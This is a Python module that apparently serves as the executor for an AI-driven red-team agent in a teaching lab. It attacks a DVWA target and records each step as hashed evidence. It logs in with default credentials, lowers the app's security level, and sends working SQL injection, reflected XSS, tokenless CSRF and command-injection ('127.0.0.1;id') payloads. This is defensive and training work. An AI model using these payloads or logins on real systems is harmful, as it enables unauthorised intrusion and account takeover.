# المنفّذ: الحاجة الوحيدة اللي بتلمس الهدف. كل حاجة بيعملها بتتسجّل كدليل بوقت وبصمة.
"""executor.py - the only part of the system that touches the target.

The guard decides. This file acts. Everything it does is recorded as Evidence:
what was asked, what came back, when, and a hash of the output.
"""

import hashlib
import http.cookiejar
import re
import socket
import subprocess
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime, timezone
from urllib.parse import urlparse

from contracts import Evidence

USER_AGENT = "trident-red/0.1 (CNC418 lab)"

XSS_MARKER = "tridentxss7391"
SQLI_ERRORS = ("you have an error in your sql syntax", "mysqli_sql_exception",
               "warning: mysql", "unclosed quotation mark", "sqlstate[")


def _now():
    # _now(): current UTC timestamp — بيرجّع الوقت الحالي بالتوقيت العالمي في صيغة موحّدة
    return datetime.now(timezone.utc).isoformat(timespec="seconds")


def _hash(text):
    # _hash(): sha256 of the output — بصمة للمخرج عشان الدليل ما يتغيّرش
    return hashlib.sha256(text.encode("utf-8", "replace")).hexdigest()


def _host(url):
    # _host(): hostname from a url — بيطلّع اسم الهوست من اللينك
    return (urlparse(url).hostname or "").lower()


class Executor:
    def __init__(self, timeout=5):
        # __init__(): one session per run — كوكي جار واحد للرن كله عشان السلسلة تفضل متماسكة
        self.timeout = timeout
        # One cookie jar per run: the session is how a chain holds together.
        self._jar = http.cookiejar.CookieJar()
        self._opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self._jar)
        )

    # --- the one public method --------------------------------------------
    def run(self, step, step_index, ref):
        # run(): execute one allowed step — بينفّذ الخطوة ويسجّل نتيجتها كدليل، وحتى الكراش بيبقى دليل
        started = _now()
        try:
            ok, code, out, err = self._dispatch(step)
        except Exception as exc:              # a crash is evidence too
            ok, code, out, err = False, None, "", "executor error: %r" % exc
        return Evidence(
            ref=ref,
            step_index=step_index,
            tool=step.tool,
            args=step.args,
            started_at=started,
            finished_at=_now(),
            ok=ok,
            exit_code=code,
            stdout=out[:20000],
            stderr=err[:4000],
            sha256=_hash(out),
        )

    def _dispatch(self, step):
        # _dispatch(): route tool -> method — بيوجّه كل أداة للدالة بتاعتها
        if step.tool == "http_get":
            return self._http_get(step.args)
        if step.tool == "port_check":
            return self._port_check(step.args)
        if step.tool == "nuclei":
            return self._nuclei(step.args)
        if step.tool == "web_probe":
            return self._web_probe(step.args)
        raise ValueError("no implementation for tool %s" % step.tool)

    # --- the tools --------------------------------------------------------
    def _http_get(self, args):
        # _http_get(): GET inside scope — بيجيب الصفحة، والـ redirect برّه النطاق بيتحسب فشل
        url = args["url"]
        req = urllib.request.Request(url, headers={"User-Agent": USER_AGENT})
        try:
            resp = self._opener.open(req, timeout=self.timeout)
        except urllib.error.HTTPError as exc:
            resp = exc                      # a 403 or a 404 is an answer, not a crash
        with resp:
            status = getattr(resp, "status", getattr(resp, "code", 0))
            final = resp.geturl()
            body = resp.read(200000).decode("utf-8", "replace")
        head = "HTTP %s\nfinal_url: %s\n\n" % (status, final)
        if _host(final) != _host(url):
            # a redirect is how an agent leaves the scope by accident
            return False, status, head + body, "redirected off scope: %s" % final
        return True, status, head + body, ""

    def _port_check(self, args):
        # _port_check(): TCP connect test — بيجرّب يفتح البورت ويقرا البانر لو فتح
        host, port = args["host"], int(args["port"])
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.settimeout(self.timeout)
            rc = sock.connect_ex((host, port))
            banner = ""
            if rc == 0:
                try:
                    sock.settimeout(1.0)
                    banner = sock.recv(256).decode("utf-8", "replace")
                except Exception:
                    banner = ""
        out = "connect_ex=%d\nbanner=%r" % (rc, banner)
        return rc == 0, rc, out, "" if rc == 0 else "connection failed"

    def _nuclei(self, args):
        """Run the nuclei scanner against one in-scope url.

        nuclei is a separate program, so we call it with a fixed argument list
        and never build a shell string: nothing from the model reaches a shell.
        """
        # _nuclei(): run the scanner safely — بينادي nuclei بقائمة arguments ثابتة، من غير شِل
        url = args["url"]
        budget = int(args.get("timeout", 180))
        cmd = ["nuclei", "-u", url, "-jsonl", "-silent", "-no-color",
               "-retries", "0", "-timeout", "2", "-rl", "500", "-c", "100"]
        try:
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=budget)
        except FileNotFoundError:
            return False, None, "", "nuclei is not installed or not on PATH"
        except subprocess.TimeoutExpired:
            return False, None, "", "nuclei exceeded its %ds budget" % budget
        out = proc.stdout[:200000]
        return proc.returncode == 0, proc.returncode, out, proc.stderr[:4000]

    # --- web application probes: login, then the chain --------------------
    def _web_probe(self, args):
        """One authenticated web step: login, sqli or xss.

        The session cookie from login is reused, which is what lets the next
        step act on a page that only exists after authentication.
        """
        # _web_probe(): login / sqli / xss / csrf / cmd — بيختار الأكشن المطلوب وينفّذه
        action = str(args.get("action", "")).lower()
        base = str(args.get("url", "")).rstrip("/")
        if action == "login":
            return self._probe_login(base, args)
        if action == "sqli":
            return self._probe_sqli(base)
        if action == "xss":
            return self._probe_xss(base)
        if action == "csrf":
            return self._probe_csrf(base)
        if action == "cmd":
            return self._probe_cmd(base)
        return False, None, "", "unknown web_probe action %r" % action

    def _get(self, url):
        # _get(): authenticated GET — بيجيب صفحة بنفس الجلسة الحالية
        req = urllib.request.Request(url, headers={"User-Agent": USER_AGENT})
        try:
            resp = self._opener.open(req, timeout=self.timeout)
        except urllib.error.HTTPError as exc:
            resp = exc
        with resp:
            status = getattr(resp, "status", getattr(resp, "code", 0))
            return status, resp.read(400000).decode("utf-8", "replace")

    def _probe_login(self, base, args):
        # _probe_login(): log in + set security low — بيعمل لوجين، يمسك الـ token ويثبّت المستوى
        user = str(args.get("username", "admin"))
        password = str(args.get("password", "password"))
        _, form = self._get(base + "/login.php")
        mm = re.search("user_token[^>]*value=[\"\']([^\"\']+)", form)
        token = mm.group(1) if mm else ""
        data = {"username": user, "password": password, "Login": "Login"}
        if token:
            data["user_token"] = token
        req = urllib.request.Request(
            base + "/login.php",
            data=urllib.parse.urlencode(data).encode("utf-8"),
            headers={"User-Agent": USER_AGENT,
                     "Content-Type": "application/x-www-form-urlencoded"},
        )
        try:
            resp = self._opener.open(req, timeout=self.timeout)
        except urllib.error.HTTPError as exc:
            resp = exc
        with resp:
            status = getattr(resp, "status", getattr(resp, "code", 0))
            resp.read(200000)
        _, sec = self._get(base + "/security.php")
        mm2 = re.search("user_token[^>]*value=[\"\']([^\"\']+)", sec)
        tok = mm2.group(1) if mm2 else ""
        secdata = {"security": "low", "seclev_submit": "Submit"}
        if tok:
            secdata["user_token"] = tok
        secreq = urllib.request.Request(
            base + "/security.php",
            data=urllib.parse.urlencode(secdata).encode("utf-8"),
            headers={"User-Agent": USER_AGENT,
                     "Content-Type": "application/x-www-form-urlencoded"},
        )
        try:
            self._opener.open(secreq, timeout=self.timeout).read()
        except urllib.error.HTTPError:
            pass
        _, home = self._get(base + "/index.php")
        logged = "logout.php" in home.lower()
        out = ("CHAIN-STEP 1: login - HTTP %s - token: %s - session: %s - logged_in: %s") % (
            status, "yes" if token else "no",
            ", ".join(sorted(c.name for c in self._jar)) or "(none)",
            "yes" if logged else "no")
        return logged, status, out, "" if logged else "the session did not reach an authenticated page"

    def _probe_sqli(self, base):
        """Boolean test: the injected OR must return more rows than the plain id."""
        # _probe_sqli(): boolean SQLi — بيقارن عدد الصفوف قبل وبعد الحقن
        plain = base + "/vulnerabilities/sqli/?id=1&Submit=Submit"
        _, before = self._get(plain)
        payload = "1' OR '1'='1"
        url = base + "/vulnerabilities/sqli/?id=" + urllib.parse.quote(payload) + "&Submit=Submit"
        status, after = self._get(url)
        n_before = before.lower().count("first name")
        n_after = after.lower().count("first name")
        confirmed = n_after > n_before and n_before > 0
        out = ("CHAIN-STEP 2: SQL injection - HTTP %s | payload: %s | rows_before: %d | rows_after: %d | confirmed: %s") % (
            status, payload, n_before, n_after, "yes" if confirmed else "no")
        return confirmed, status, out, "" if confirmed else "row count did not change under injection"

    def _probe_xss(self, base):
        # _probe_xss(): reflected XSS — بيشوف السكربت رجع في الصفحة من غير تهريب
        payload = "<script>alert('%s')</script>" % XSS_MARKER
        url = base + "/vulnerabilities/xss_r/?name=" + urllib.parse.quote(payload)
        status, body = self._get(url)
        reflected = payload in body
        escaped = "&lt;script&gt;" in body
        out = ("CHAIN-STEP 3: reflected XSS - HTTP %s | payload: %s | reflected_unencoded: %s | escaped: %s | confirmed: %s") % (
            status, payload, "yes" if reflected else "no",
            "yes" if escaped else "no", "yes" if reflected else "no")
        if "login.php" in body.lower() and not reflected:
            out += " | note: response looks like the login page, session lost"
        return reflected, status, out, "" if reflected else "payload was not reflected unencoded"

    def _probe_csrf(self, base):
        """DVWA changes the password over a plain GET with no token.
        We set it to the same value, so the proof costs nothing.
        """
        # _probe_csrf(): tokenless password change — بيراجع هل تغيير كلمة السر حصل من غير رمز تحقق
        url = (base + "/vulnerabilities/csrf/?password_new=password"
                       "&password_conf=password&Change=Change")
        status, body = self._get(url)
        confirmed = "password changed" in body.lower()
        out = ("CHAIN-STEP 4: CSRF probe - HTTP %s - confirmed: %s\n\n%s") % (
            status, "yes" if confirmed else "no", body[:900])
        return confirmed, status, out, "" if confirmed else "app refused a tokenless request"

    def _probe_cmd(self, base):
        """Command injection: send an extra shell command after the ip value."""
        # _probe_cmd(): command injection — بيحقن أمر بعد الـ ip وبيدوّر على ناتج الأمر
        payload = "127.0.0.1;id"
        data = urllib.parse.urlencode({"ip": payload, "Submit": "Submit"}).encode("utf-8")
        req = urllib.request.Request(
            base + "/vulnerabilities/exec/", data=data,
            headers={"User-Agent": USER_AGENT,
                     "Content-Type": "application/x-www-form-urlencoded"},
        )
        try:
            resp = self._opener.open(req, timeout=self.timeout)
        except urllib.error.HTTPError as exc:
            resp = exc
        with resp:
            status = getattr(resp, "status", getattr(resp, "code", 0))
            body = resp.read(400000).decode("utf-8", "replace")
        confirmed = "uid=" in body
        out = ("CHAIN-STEP 5: command injection - HTTP %s - payload %s - confirmed: %s\n\n%s") % (
            status, payload, "yes" if confirmed else "no", body[:900])
        return confirmed, status, out, "" if confirmed else "no command output in the response"
